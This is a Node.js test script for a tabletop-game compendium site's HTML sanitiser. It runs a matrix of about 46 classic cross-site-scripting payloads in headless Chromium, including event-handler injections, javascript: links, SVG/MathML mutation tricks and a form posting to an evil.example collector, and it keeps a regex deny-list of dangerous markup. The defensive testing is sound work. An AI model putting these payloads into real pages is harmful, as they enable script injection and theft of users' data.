#!/usr/bin/env node
/**
 * Real-browser check of the client's sanitiser (packages/client/src/utils/safeHtml.ts).
 *
 *   node scripts/check-safe-html.mjs                       # the payload matrix + official text found in tests/data
 *   node scripts/check-safe-html.mjs --db                  # + every description in the local dev database (port 5433)
 *   node scripts/check-safe-html.mjs --live <cache.json>   # + descriptions cached from the public compendium API
 *   node scripts/check-safe-html.mjs --fetch-live <cache.json> [--categories monster,trap,...]
 *                                                          # (from SITE_ORIGIN in scripts/lib/site-settings.mjs, else
 *                                                          #  the local API, said in one line)
 *                                                          #   fill that cache first (read-only GETs, 4 at a time)
 *   --cache <dir>                                          # where data/cache lives (default: this checkout's)
 *   --no-sanitise                                          # self-check: hand markup through unchanged; hostile cases must FAIL
 *   --report <file.json>                                   # write the markup measurement and any differences
 *
 * What it proves, in headless Chromium (never a visible window):
 *   1. Hostile markup comes out inert: checked on the cleaned string, and by putting the cleaned markup into a live
 *      page and confirming a sentinel function was never called — after images had time to load and fail, and
 *      after the inserted markup was re-read and re-inserted (markup that changes shape when parsed twice).
 *   2. Ordinary formatting comes out unchanged.
 *   3. Official compendium text comes out unchanged: every description is compared with itself after the same DOM
 *      parse (so only real removals count). It also lists the tags, attributes and class names official text uses —
 *      the measurement the allow-list was written from.
 *
 * Exit 0 only when every case passes and no official description changed.
 */
import { readFileSync, readdirSync, existsSync, writeFileSync, statSync } from 'node:fs';
import { createRequire } from 'node:module';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { compendiumApiBase } from './lib/site-settings.mjs';

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const require = createRequire(join(ROOT, 'package.json'));
const args = process.argv.slice(2);
const flag = (name) => args.includes(name);
const opt = (name) => { const i = args.indexOf(name); return i >= 0 ? args[i + 1] : undefined; };

// ── 1. Bundle the sanitiser for the page ────────────────────────────────────
async function bundle() {
  const esbuild = require('esbuild');
  const out = await esbuild.build({
    stdin: {
      contents: `export * from './packages/client/src/utils/safeHtml.ts'; export * as url from './packages/client/src/utils/safeUrl.ts';`,
      resolveDir: ROOT, loader: 'ts', sourcefile: 'safe-html-entry.ts',
    },
    bundle: true, format: 'iife', globalName: '__safe', write: false, platform: 'browser', target: 'es2020',
    logLevel: 'silent',
  });
  return out.outputFiles[0].text;
}

// ── 2. The payload matrix ───────────────────────────────────────────────────
// Every hostile case calls __pwn('<id>') if any part of it runs. Strings are the classic shapes; none is new.
const HOSTILE = [
  ['inline handler on img', `<img src=x onerror="__pwn('img-onerror')">`],
  ['inline handler on body-ish tags', `<p onclick="__pwn('p-onclick')" onmouseover="__pwn('p-over')">t</p><div onfocus="__pwn('div-focus')" tabindex=1 autofocus>d</div>`],
  ['script element', `<script>__pwn('script')</script>`],
  ['script with src', `<script src="data:text/javascript,__pwn('script-src')"></script>`],
  ['uppercase / broken script', `<SCRIPT>__pwn('SCRIPT')</SCRIPT><scr<script>ipt>__pwn('split')</script>`],
  ['javascript: link', `<a href="javascript:__pwn('js-link')">x</a>`],
  ['javascript: link, mixed case and entities', `<a href="JaVaScRiPt:__pwn('js-case')">x</a><a href="jav&#x09;ascript:__pwn('js-tab')">y</a><a href="&#106;avascript:__pwn('js-ent')">z</a>`],
  ['javascript: link with leading spaces/controls', `<a href=" \u0001javascript:__pwn('js-ctl')">x</a>`],
  ['data: link', `<a href="data:text/html,<script>__pwn('data-link')</script>">x</a>`],
  ['data: image that is SVG', `<img src="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIG9ubG9hZD0iX19wd24oJ3N2Zy1kYXRhJykiLz4=">`],
  ['vbscript link', `<a href="vbscript:msgbox(1)">x</a>`],
  ['svg onload', `<svg onload="__pwn('svg-onload')"><circle r=5 /></svg>`],
  ['svg script / animate', `<svg><script>__pwn('svg-script')</script><animate onbegin="__pwn('svg-animate')" attributeName=x dur=1s></svg>`],
  ['svg use / foreignObject', `<svg><foreignObject><img src=x onerror="__pwn('fo')"></foreignObject></svg>`],
  ['mathml tricks', `<math><mtext><table><mglyph><style><img src=x onerror="__pwn('math-style')"></style></mglyph></table></mtext></math>`],
  ['math href', `<math href="javascript:__pwn('math-href')"><mi>x</mi></math>`],
  ['noscript mutation', `<noscript><p title="</noscript><img src=x onerror=__pwn('noscript')>"></noscript>`],
  ['style element break-out', `<style><img src=x onerror="__pwn('style-img')"></style>`],
  ['template / xmp / title nesting', `<template><img src=x onerror="__pwn('template')"></template><xmp><img src=x onerror="__pwn('xmp')"></xmp><title><img src=x onerror="__pwn('title')"></title>`],
  ['comment mutation', `<!--><img src=x onerror="__pwn('comment')">--><p>ok</p>`],
  ['attribute break-out', `<p title="a&quot; onmouseover=&quot;__pwn('attr')">x</p><img alt="\`" src=x onerror="__pwn('backtick')">`],
  ['malformed nesting', `<p><b><i>a</b>c</i></p><table><tr><td><form><input onfocus="__pwn('nest-input')" autofocus></form></td></tr></table>`],
  ['textarea / select mutation', `<textarea><img src=x onerror="__pwn('textarea')"></textarea><select><option><img src=x onerror="__pwn('select')"></option></select>`],
  ['style attribute overlay', `<div style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:99999;background:red">cover</div>`],
  ['style attribute url', `<span style="background:url(javascript:__pwn('style-url'))">s</span>`],
  ['site layout class borrowing', `<div class="modal-backdrop ilb-overlay flavor">c</div>`],
  ['form and input', `<form action="https://evil.example/collect" method=post><input name=p type=password><button formaction="javascript:__pwn('formaction')">Go</button></form>`],
  ['iframe with srcdoc', `<iframe srcdoc="<script>parent.__pwn('srcdoc')</script>"></iframe>`],
  ['iframe with javascript src', `<iframe src="javascript:parent.__pwn('iframe-js')"></iframe>`],
  ['object and embed', `<object data="javascript:__pwn('object')"></object><embed src="javascript:__pwn('embed')">`],
  ['base element', `<base href="javascript:__pwn('base')//"><a href="x">rel</a>`],
  ['meta refresh', `<meta http-equiv="refresh" content="0;url=javascript:__pwn('meta')">`],
  ['link import / stylesheet', `<link rel=stylesheet href="https://evil.example/x.css"><link rel=import href="data:text/html,<script>__pwn('link')</script>">`],
  ['video / audio / source handlers', `<video><source onerror="__pwn('source')"></video><audio src=x onerror="__pwn('audio')"></audio>`],
  ['details ontoggle', `<details open ontoggle="__pwn('details')"><summary>s</summary></details>`],
  ['img srcset / usemap', `<img srcset="javascript:__pwn('srcset') 1x" src="https://example.com/a.png"><map><area href="javascript:__pwn('area')"></map>`],
  ['data attributes and aria', `<p data-v-x="1" aria-label="x" id="app" name="cookie">named</p>`],
  ['custom element', `<x-evil onclick="__pwn('custom')">c</x-evil><h4e-thing is="x">c</h4e-thing>`],
  ['target and window names', `<a href="https://example.com" target="_top">t</a><a href="https://example.com" target="evilname">n</a>`],
  ['protocol-relative link', `<a href="//evil.example/x">pr</a>`],
  ['http image (not https)', `<img src="http://example.com/a.png">`],
  ['danger in table attributes', `<table background="javascript:__pwn('tbl-bg')"><tr><td colspan="2 onmouseover=__pwn('colspan')">c</td></tr></table>`],
  ['DOM clobbering names', `<img name="getElementById" src="https://example.com/a.png"><form id="__pwn"></form><a id="defaultView" name="x" href="#">d</a>`],
  ['namespace confusion', `<svg></p><style><a id="</style><img src=x onerror=__pwn('ns')>">`],
  ['entity-encoded handler', `<img src=x &#111;nerror="__pwn('ent-handler')">`],
  ['null byte in tag', `<scr\u0000ipt>__pwn('null')</scr\u0000ipt><img src=x o\u0000nerror="__pwn('null2')">`],
];

/** Ordinary formatting: must come out exactly as it went in (after the same DOM parse). */
const BENIGN = [
  ['plain text', 'A blink dog, a displacer beast & a fey panther < 3 squares away.'],
  ['official power block', `<h1 class=atwillpower>Subtle Cut<span class=level>Fighter Attack 5</span></h1><p class=flavor><i>You deftly maneuver.</i></p><p class=powerstat><b>Daily</b> ✦ <b>Martial</b>, <b>Weapon</b><br><b>Standard Action</b> <b>Melee</b> weapon</p><p class=powerstat><b>Target</b>: One creature</p><p class=flavor><b>Hit</b>: 2[W] + Strength modifier damage.</p><p class=publishedIn>Published in Martial Power, page 12.</p>`],
  ['official monster block', `<h1 class=monster>Aarakocra Darter<br><span class=type>Medium natural humanoid</span><br><span class=level>Level 7 Controller<span class=xp> XP 300</span></span></h1><table class=bodytable><tr><td><b>HP</b> 80; <b>Bloodied</b> 40<td class=rightalign><b>Initiative</b> +7</table><p class=flavorIndent>Indented.</p><p class=alt>alt row</p>`],
  ['skill rule box', 'Make an Acrobatics check.\r<rule>Balance: part of a move action.\r♦\tDC: See the table.</rule>\r<table>Surface\tAcrobatics DC\rNarrow\t20</table>'],
  ['lists and headings', '<h2>Heading</h2><h3>Sub</h3><ul><li>one</li><li><b>two</b></li></ul><ol><li>first</li></ol><dl><dt>Term</dt><dd>Def</dd></dl>'],
  ['table with spans', '<table><thead><tr><th colspan="2">Head</th></tr></thead><tbody><tr><td rowspan="2">a</td><td>b</td></tr></tbody></table>'],
  ['emphasis', '<p><strong>Strong</strong>, <em>em</em>, <u>u</u>, <s>s</s>, <sub>2</sub>, <sup>3</sup>, <small>sm</small>, <mark>hit</mark></p><hr><blockquote>q</blockquote><pre>pre</pre><code>c</code>'],
  ['site links', '<a href="/entry/35581652-171c-4a2b-bbb6-403218c84978">Aarakocra Darter</a> <a href="#hit">jump</a>'],
  ['external link gets rel', '<a href="https://dndungeon.com/x" rel="noopener noreferrer">DnDungeon</a>'],
  ['external link in a new tab', '<a href="https://example.com/" target="_blank" rel="noopener noreferrer">ex</a>'],
  ['images', '<img src="https://firebasestorage.googleapis.com/v0/b/x/o/a.png?alt=media" alt="Portrait"><img src="/portraits/og-default.png" alt=""><img src="data:image/png;base64,iVBORw0KGgo=" alt="p">'],
  ['search snippet', '…the <mark>repeat</mark> the attack &amp; &lt;b&gt;…'],
];

/** What the markup left in the page must never contain (tags and attribute names, plus address values). */
const FORBIDDEN = [
  /<script/i, /<style/i, /<svg/i, /<math/i, /<iframe/i, /<frame/i, /<object/i, /<embed/i, /<form/i, /<input/i,
  /<button/i, /<textarea/i, /<select/i, /<base/i, /<meta/i, /<link/i, /<template/i, /<noscript/i, /<video/i,
  /<audio/i, /<source/i, /<area/i, /<map/i, /<details/i, /\son[a-z]+\s*=/i, /\sstyle\s*=/i, /\ssrcset\s*=/i,
  /\ssrcdoc\s*=/i, /\saction\s*=/i, /\sformaction\s*=/i, /\sbackground\s*=/i, /\sid\s*=/i, /\sname\s*=/i,
  /\sdata-[a-z-]*\s*=/i, /javascript:/i, /vbscript:/i, /data:text/i, /data:image\/svg/i, /href="\/\//i,
  /target="(?!_blank")/i, /\sis\s*=/i,
];

// ── 3. Official text, wherever it can be read locally ──────────────────────
function collectDescriptions(value, out, source) {
  if (Array.isArray(value)) { for (const v of value) collectDescriptions(v, out, source); return; }
  if (!value || typeof value !== 'object') return;
  for (const [k, v] of Object.entries(value)) {
    if (k === 'description' && typeof v === 'string' && v) {
      const id = value.id ?? value.internalId ?? value.name ?? '?';
      out.push({ source, id: String(id), category: value.category ?? null, html: v });
    } else if (v && typeof v === 'object') collectDescriptions(v, out, source);
  }
}

function localCorpus() {
  const out = [];
  const bundles = join(ROOT, 'tests', 'data', 'bundles');
  if (existsSync(bundles)) {
    for (const f of readdirSync(bundles)) {
      if (!f.endsWith('.json')) continue;
      try { collectDescriptions(JSON.parse(readFileSync(join(bundles, f), 'utf8')), out, `bundles/${f}`); } catch { /* not JSON */ }
    }
  }
  const fixtures = join(ROOT, 'tests', 'data', 'http-fixtures.json');
  if (existsSync(fixtures)) collectDescriptions(JSON.parse(readFileSync(fixtures, 'utf8')), out, 'http-fixtures');
  // Recorded API answers kept by audits (not tracked; read when present). Homebrew audit copies are skipped:
  // they are user text, not official.
  for (const dir of ['monster-audit', 'pc-power-audit']) {
    const d = join(opt('--cache') ?? join(ROOT, 'data', 'cache'), dir);
    if (!existsSync(d)) continue;
    for (const f of readdirSync(d)) {
      if (!f.endsWith('.json') || statSync(join(d, f)).size > 5_000_000) continue;
      try { collectDescriptions(JSON.parse(readFileSync(join(d, f), 'utf8')), out, `cache/${dir}`); } catch { /* skip */ }
    }
  }
  return out;
}

async function dbCorpus() {
  const pg = require('pg');
  const client = new pg.Client({ connectionString: process.env.DATABASE_URL_READONLY ?? 'postgresql://postgres:postgres@localhost:5433/heroic4e' });
  await client.connect();
  try {
    const { rows } = await client.query(`SELECT id, category, description FROM entries WHERE description IS NOT NULL AND description <> ''`);
    return rows.map(r => ({ source: 'local-db', id: r.id, category: r.category, html: r.description }));
  } finally {
    await client.end();
  }
}

async function fetchLive(cacheFile, categories) {
  const BASE = compendiumApiBase({ label: 'check-safe-html' });
  const have = existsSync(cacheFile) ? JSON.parse(readFileSync(cacheFile, 'utf8')) : {};
  const get = async (url) => {
    for (let i = 0; i < 4; i++) {
      try {
        const r = await fetch(url, { headers: { 'User-Agent': 'heroic4e-markup-check' } });
        if (r.ok) return await r.json();
        if (r.status === 404) return null;
      } catch { /* retry */ }
      await new Promise(res => setTimeout(res, 500 * (i + 1)));
    }
    return null;
  };
  for (const cat of categories) {
    const ids = [];
    let cursor = null;
    do {
      const j = await get(`${BASE}/api/entries?category=${encodeURIComponent(cat)}&limit=200${cursor ? `&cursor=${encodeURIComponent(cursor)}` : ''}`);
      if (!j) break;
      ids.push(...j.items.map(i => i.id));
      cursor = j.cursor;
    } while (cursor);
    const todo = ids.filter(id => !(id in have));
    let next = 0;
    const worker = async () => {
      while (next < todo.length) {
        const id = todo[next++];
        const j = await get(`${BASE}/api/entries/${id}`);
        have[id] = j?.entry ? { category: j.entry.category, name: j.entry.name, description: j.entry.description ?? null } : null;
      }
    };
    await Promise.all([worker(), worker(), worker(), worker()]);
    writeFileSync(cacheFile, JSON.stringify(have));
    console.log(`  live ${cat}: ${ids.length} entries (${todo.length} fetched)`);
  }
}

function liveCorpus(cacheFile) {
  const have = JSON.parse(readFileSync(cacheFile, 'utf8'));
  return Object.entries(have)
    .filter(([, v]) => v && typeof v.description === 'string' && v.description)
    .map(([id, v]) => ({ source: 'live-api', id, category: v.category, html: v.description }));
}

// ── 4. Run ──────────────────────────────────────────────────────────────────
const { chromium } = require('playwright');

async function main() {
  const code = await bundle();
  let corpus = localCorpus();
  if (flag('--db')) corpus = corpus.concat(await dbCorpus());
  const liveFile = opt('--fetch-live') ?? opt('--live');
  if (opt('--fetch-live')) {
    const cats = (opt('--categories') ?? 'monster,trap,poison,disease,glossary,deity,companion,monster-template,monster-theme,familiar').split(',');
    await fetchLive(opt('--fetch-live'), cats);
  }
  if (liveFile && existsSync(liveFile)) corpus = corpus.concat(liveCorpus(liveFile));
  // One copy of each distinct text.
  const seen = new Set();
  corpus = corpus.filter(d => (seen.has(d.html) ? false : (seen.add(d.html), true)));

  const browser = await chromium.launch({ headless: true, channel: 'chromium' });
  let failed = 0;
  try {
    const page = await browser.newPage();
    // A blank page on a real origin, so relative links resolve the way they do on the site.
    await page.route('https://heroic4e.test/**', route => route.fulfill({
      status: 200, contentType: 'text/html', body: '<!doctype html><html><head></head><body><div id="host"></div><div id="host2"></div></body></html>',
    }));
    // Nothing a payload names may load from the network; the sentinel would be the only way to notice it ran.
    await page.route(/^(?!https:\/\/heroic4e\.test\/).*/, route => route.abort());
    await page.goto('https://heroic4e.test/');
    await page.addScriptTag({ content: code });
    if (flag('--no-sanitise')) {
      // Harness self-check: with the sanitiser switched off every hostile case must FAIL, proving the checks bite.
      await page.evaluate(() => { const real = window.__safe; window.__safe = { ...real, safeHtml: (s) => String(s ?? '') }; });
    }
    await page.evaluate(() => {
      window.__fired = [];
      window.__pwn = (id) => { window.__fired.push(String(id)); };
    });

    // Hostile cases.
    console.log(`\nHostile markup (${HOSTILE.length} cases): must come out inert`);
    for (const [name, input] of HOSTILE) {
      const res = await page.evaluate(async (input) => {
        const byId = (id) => Document.prototype.getElementById.call(document, id);
        window.__fired = [];
        const clean = window.__safe.safeHtml(input);
        const host = byId('host');
        host.innerHTML = clean;
        // Re-read and re-insert: markup that changes shape on a second parse is caught here.
        const reparsed = host.innerHTML;
        const host2 = byId('host2');
        host2.innerHTML = reparsed;
        // Hover and focus everything, then give images time to load and fail.
        for (const el of [...host.querySelectorAll('*'), ...host2.querySelectorAll('*')]) {
          for (const type of ['mouseover', 'mouseenter', 'click', 'focus', 'animationstart', 'toggle']) {
            try { el.dispatchEvent(new Event(type, { bubbles: true })); } catch { /* ignore */ }
          }
          if (typeof el.focus === 'function') try { el.focus(); } catch { /* ignore */ }
        }
        await new Promise(r => setTimeout(r, 120));
        // Every address left in the page must pass the site's address rules.
        const badAddr = [];
        for (const el of [...host.querySelectorAll('*'), ...host2.querySelectorAll('*')]) {
          for (const a of el.getAttributeNames()) {
            const v = el.getAttribute(a) ?? '';
            if (a === 'href' && window.__safe.url.safeLinkUrl(v) !== v) badAddr.push(`${el.tagName} href=${v}`);
            if (a === 'src' && window.__safe.url.safeImageUrl(v) == null) badAddr.push(`${el.tagName} src=${v}`);
            if (/^on|^style$|^srcdoc$|^action$|^formaction$|^xlink:href$|^srcset$/.test(a)) badAddr.push(`${el.tagName} ${a}`);
          }
          for (const cl of (el.getAttribute('class') ?? '').split(/\s+/)) {
            if (cl && !window.__safe.SAFE_HTML_CLASSES.has(cl)) badAddr.push(`${el.tagName} class=${cl}`);
          }
          const cs = getComputedStyle(el);
          if (cs.position === 'fixed' || cs.position === 'absolute') badAddr.push(`${el.tagName} position:${cs.position}`);
        }
        const twice = window.__safe.safeHtml(reparsed);
        // The markup that is left, as tags and attribute names (with the address values): what the forbidden list
        // is checked against, so words inside text or a title never count as markup.
        const skeleton = [...host.querySelectorAll('*'), ...host2.querySelectorAll('*')].map(el => `<${el.tagName.toLowerCase()}${
          el.getAttributeNames().map(a => ` ${a}="${['href', 'src', 'target'].includes(a) ? el.getAttribute(a) : ''}"`).join('')}>`).join('');
        const out = { clean, skeleton, fired: [...window.__fired], badAddr, stable: twice === reparsed };
        host.innerHTML = ''; host2.innerHTML = '';
        return out;
      }, input).catch(err => ({ error: String(err?.message ?? err) }));
      const problems = [];
      if (res.error) {
        failed++;
        console.log(`  FAIL ${name}\n         the check itself broke: ${res.error.split('\n')[0]}`);
        await page.evaluate(() => { for (const id of ['host', 'host2']) { const el = Document.prototype.getElementById.call(document, id); if (el) el.innerHTML = ''; } }).catch(() => {});
        continue;
      }
      if (res.fired.length) problems.push(`sentinel fired: ${res.fired.join(', ')}`);
      for (const re of FORBIDDEN) if (re.test(res.skeleton)) problems.push(`markup left in the page matches ${re}`);
      if (res.badAddr.length) problems.push(`left in the page: ${res.badAddr.join('; ')}`);
      if (!res.stable) problems.push('not stable when cleaned a second time');
      const ok = problems.length === 0;
      if (!ok) failed++;
      console.log(`  ${ok ? 'ok  ' : 'FAIL'} ${name}${ok ? '' : `\n         ${problems.join('\n         ')}\n         cleaned: ${JSON.stringify(res.clean).slice(0, 300)}`}`);
    }
    // The page stayed where it was (no meta refresh, base change or navigation happened).
    const stillHere = page.url() === 'https://heroic4e.test/';
    if (!stillHere) failed++;
    console.log(`  ${stillHere ? 'ok  ' : 'FAIL'} the page never navigated away (${page.url()})`);
    const firedTotal = await page.evaluate(() => window.__fired.length);
    if (firedTotal) failed++;

    // Benign cases.
    console.log(`\nOrdinary formatting (${BENIGN.length} cases): must come out unchanged`);
    for (const [name, input] of BENIGN) {
      const res = await page.evaluate((input) => {
        const doc = document.implementation.createHTMLDocument('');
        const d = doc.createElement('div');
        d.innerHTML = input;
        const g = doc.createElement('div');
        g.innerHTML = window.__safe.safeHtml(input);
        return { want: d.innerHTML, got: g.innerHTML };
      }, input);
      const ok = res.want === res.got;
      if (!ok) failed++;
      console.log(`  ${ok ? 'ok  ' : 'FAIL'} ${name}${ok ? '' : `\n         want: ${JSON.stringify(res.want).slice(0, 300)}\n         got:  ${JSON.stringify(res.got).slice(0, 300)}`}`);
    }
    // Rules the matrix states in words: external links carry rel, a link without it gets it.
    const relCheck = await page.evaluate(() => window.__safe.safeHtml('<a href="https://example.com/">x</a>'));
    const relOk = relCheck === '<a href="https://example.com/" rel="noopener noreferrer">x</a>';
    if (!relOk) failed++;
    console.log(`  ${relOk ? 'ok  ' : 'FAIL'} a link leaving the site gets rel="noopener noreferrer" (${relCheck})`);

    // Official text.
    console.log(`\nOfficial descriptions: ${corpus.length} distinct texts (${[...new Set(corpus.map(c => c.source.split('/')[0]))].join(', ')})`);
    const BATCH = 500;
    const tags = {}, attrs = {}, classes = {}, schemes = {};
    const diffs = [];
    const linkRule = [];
    let withMarkup = 0;
    for (let i = 0; i < corpus.length; i += BATCH) {
      const slice = corpus.slice(i, i + BATCH);
      const res = await page.evaluate((items) => {
        const doc = document.implementation.createHTMLDocument('');
        return items.map(({ html }) => {
          const d = doc.createElement('div');
          d.innerHTML = html;
          const t = {}, a = {}, c = {}, s = {};
          for (const el of d.querySelectorAll('*')) {
            const tag = el.tagName.toLowerCase();
            t[tag] = (t[tag] ?? 0) + 1;
            for (const name of el.getAttributeNames()) {
              a[`${tag}@${name}`] = (a[`${tag}@${name}`] ?? 0) + 1;
              if (name === 'class') for (const cl of el.getAttribute('class').split(/\s+/)) if (cl) c[cl] = (c[cl] ?? 0) + 1;
              if (name === 'href' || name === 'src') {
                const v = el.getAttribute(name);
                const k = `${name}:${(v.match(/^[a-z][a-z0-9+.-]*:/i)?.[0] ?? (v.startsWith('/') ? '/' : v.startsWith('#') ? '#' : 'relative'))}`;
                s[k] = (s[k] ?? 0) + 1;
              }
            }
          }
          // Both sides through the same parse: the page parses v-html the same way, so only real removals count.
          const g = doc.createElement('div');
          g.innerHTML = window.__safe.safeHtml(html);
          // The one change the link rule makes on purpose: a link leaving the site gets rel="noopener noreferrer",
          // and the old target="_new" (a new window) is written as target="_blank". Counted apart, listed.
          const j = doc.createElement('div');
          j.innerHTML = d.innerHTML;
          for (const link of j.querySelectorAll('a[href]')) {
            if (!/^https?:/i.test(link.getAttribute('href'))) continue;
            if (link.getAttribute('target') === '_new') link.setAttribute('target', '_blank');
            link.setAttribute('rel', 'noopener noreferrer');
          }
          return { want: d.innerHTML, got: g.innerHTML, justified: j.innerHTML, t, a, c, s, any: d.querySelector('*') != null };
        });
      }, slice);
      res.forEach((r, j) => {
        if (r.any) withMarkup++;
        for (const [k, v] of Object.entries(r.t)) tags[k] = (tags[k] ?? 0) + v;
        for (const [k, v] of Object.entries(r.a)) attrs[k] = (attrs[k] ?? 0) + v;
        for (const [k, v] of Object.entries(r.c)) classes[k] = (classes[k] ?? 0) + v;
        for (const [k, v] of Object.entries(r.s)) schemes[k] = (schemes[k] ?? 0) + v;
        if (r.want !== r.got && r.justified === r.got) {
          linkRule.push({ source: slice[j].source, id: slice[j].id, category: slice[j].category });
        } else if (r.want !== r.got) {
          const d = slice[j];
          let at = 0;
          while (at < r.want.length && r.want[at] === r.got[at]) at++;
          diffs.push({ source: d.source, id: d.id, category: d.category, at, want: r.want.slice(Math.max(0, at - 60), at + 120), got: r.got.slice(Math.max(0, at - 60), at + 120) });
        }
      });
    }
    const sortObj = (o) => Object.fromEntries(Object.entries(o).sort((x, y) => y[1] - x[1]));
    console.log(`  with markup: ${withMarkup}`);
    console.log(`  tags:       ${JSON.stringify(sortObj(tags))}`);
    console.log(`  attributes: ${JSON.stringify(sortObj(attrs))}`);
    console.log(`  classes:    ${JSON.stringify(sortObj(classes))}`);
    console.log(`  addresses:  ${JSON.stringify(sortObj(schemes))}`);
    console.log(`  note official descriptions whose only change is the link rule (rel added, _new → _blank): ${linkRule.length}`);
    for (const d of linkRule) console.log(`       ${d.source} ${d.category ?? ''} ${d.id}`);
    console.log(`  ${diffs.length === 0 ? 'ok  ' : 'FAIL'} official descriptions changed by cleaning (anything else): ${diffs.length} of ${corpus.length}`);
    for (const d of diffs.slice(0, 25)) {
      console.log(`       ${d.source} ${d.category ?? ''} ${d.id} @${d.at}\n         want: ${JSON.stringify(d.want)}\n         got:  ${JSON.stringify(d.got)}`);
    }
    if (diffs.length) failed++;
    if (opt('--report')) {
      writeFileSync(opt('--report'), JSON.stringify({ count: corpus.length, withMarkup, tags: sortObj(tags), attrs: sortObj(attrs), classes: sortObj(classes), schemes: sortObj(schemes), linkRule, diffs }, null, 1));
    }
  } finally {
    await browser.close();
  }
  console.log(failed === 0 ? '\nALL PASS' : `\n${failed} FAILED`);
  process.exit(failed === 0 ? 0 : 1);
}

main().catch((err) => { console.error(err); process.exit(2); });
